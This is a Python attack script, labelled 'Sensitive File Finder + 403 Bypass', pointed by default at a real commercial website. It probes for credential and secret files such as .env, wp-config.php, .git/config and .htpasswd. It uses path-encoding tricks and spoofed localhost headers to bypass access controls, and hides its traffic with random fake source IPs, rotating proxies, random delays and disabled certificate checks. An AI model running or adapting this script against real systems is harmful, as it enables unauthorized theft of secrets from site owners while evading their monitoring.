import requests
import random
import time

requests.packages.urllib3.disable_warnings()

BASE = "www.tripadvisor.com"   # Change this

SENSITIVE_PATHS = [
    "/.env",
    "/.env.local",
    "/.env.backup",
    "/.env.old",
    "/.env.prod",
    "/.env.production",
    "/.env.dev",
    "/.env.development",
    "/config.php",
    "/config.json",
    "/config.yml",
    "/config.yaml",
    "/configuration.php",
    "/wp-config.php",
    "/wp-config.php.bak",
    "/database.yml",
    "/settings.py",
    "/local_settings.py",
    "/secrets.yml",
    "/application.yml",
    "/app.config",
    "/web.config",
    "/appsettings.json",
    "/.git/config",
    "/.htpasswd",
]

PROXY_LIST = [
    # "http://proxy1:8080",
]

DELAY_MIN = 0.5
DELAY_MAX = 2.0

def get_proxy():
    if not PROXY_LIST:
        return None
    return {"http": random.choice(PROXY_LIST), "https": random.choice(PROXY_LIST)}

def random_ip():
    return f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,255)}"

def build_payloads(base, path):
    p = path.strip("/")
    return [
        f"{base}/{p}",
        f"{base}/{p}/",
        f"{base}/{p}%20",
        f"{base}/{p}%00",
        f"{base}//{p}",
        f"{base}/./{p}",
        f"{base}/{p}..;/",
        f"{base}/{p};/",
        f"{base}/{p}%2f",
        f"{base}/{p}%252f",
        f"{base}/..;/{p}",
        f"{base}/{p}?",
        f"{base}/{p}~",
        f"{base}/{p}.bak",
        f"{base}/{p}.old",
        f"{base}/{p}.copy",
        f"{base}/{p}.1",
        f"{base}/{p}.swp",   # vim swap file
    ]

HEADERS_TO_TRY = [
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Real-IP": "127.0.0.1"},
    {"X-Original-URL": "/"},
    {"X-Rewrite-URL": "/"},
    {"Client-IP": "127.0.0.1"},
    {"True-Client-IP": "127.0.0.1"},
    {"X-Custom-IP-Authorization": "127.0.0.1"},
    {"X-Remote-IP": "127.0.0.1"},
    {"X-Host": "127.0.0.1"},
]

GREEN  = "\033[92m"
YELLOW = "\033[93m"
RED    = "\033[91m"
PURPLE = "\033[95m"
CYAN   = "\033[96m"
RESET  = "\033[0m"

def color(code):
    if code == 200: return GREEN
    if code == 302: return YELLOW
    if code == 403: return RED
    if code == 500: return PURPLE
    return RESET

successes = []

def check(url, method="GET", headers={}):
    try:
        base_headers = {
            "X-Forwarded-For": random_ip(),
            "X-Real-IP": random_ip(),
        }
        base_headers.update(headers)
        r = requests.request(
            method, url,
            headers=base_headers,
            proxies=get_proxy(),
            verify=False,
            timeout=5,
            allow_redirects=False
        )
        time.sleep(random.uniform(DELAY_MIN, DELAY_MAX))
        return r.status_code, len(r.content)
    except:
        return None, None

def log(code, size, label):
    if code is None:
        print(f"  [ERR] {label}")
        return
    mark = "✅" if code == 200 else "  "
    print(f"{mark} {color(code)}[{code}]{RESET} {label}  (size: {size})")
    if code == 200:
        successes.append(label)

# ── MAIN ──────────────────────────────────────────────
print(f"\n{'='*60}")
print(f"  Sensitive File Finder + 403 Bypass")
print(f"  Target : {BASE}")
print(f"  Paths  : {len(SENSITIVE_PATHS)}")
print(f"{'='*60}")

for path in SENSITIVE_PATHS:
    print(f"\n{CYAN}[→] Scanning: {path}{RESET}")

    # URL payloads
    for url in build_payloads(BASE, path):
        code, size = check(url)
        log(code, size, url)

    # Header bypass on direct path
    target = BASE + path
    for h in HEADERS_TO_TRY:
        code, size = check(target, headers=h)
        log(code, size, f"Header {h}")

# ── SUMMARY ───────────────────────────────────────────
print(f"\n{'='*60}")
print(f"  ✅ Exposed Files Found: {len(successes)}")
for s in successes:
    print(f"  {GREEN}→ {s}{RESET}")
print(f"{'='*60}\n")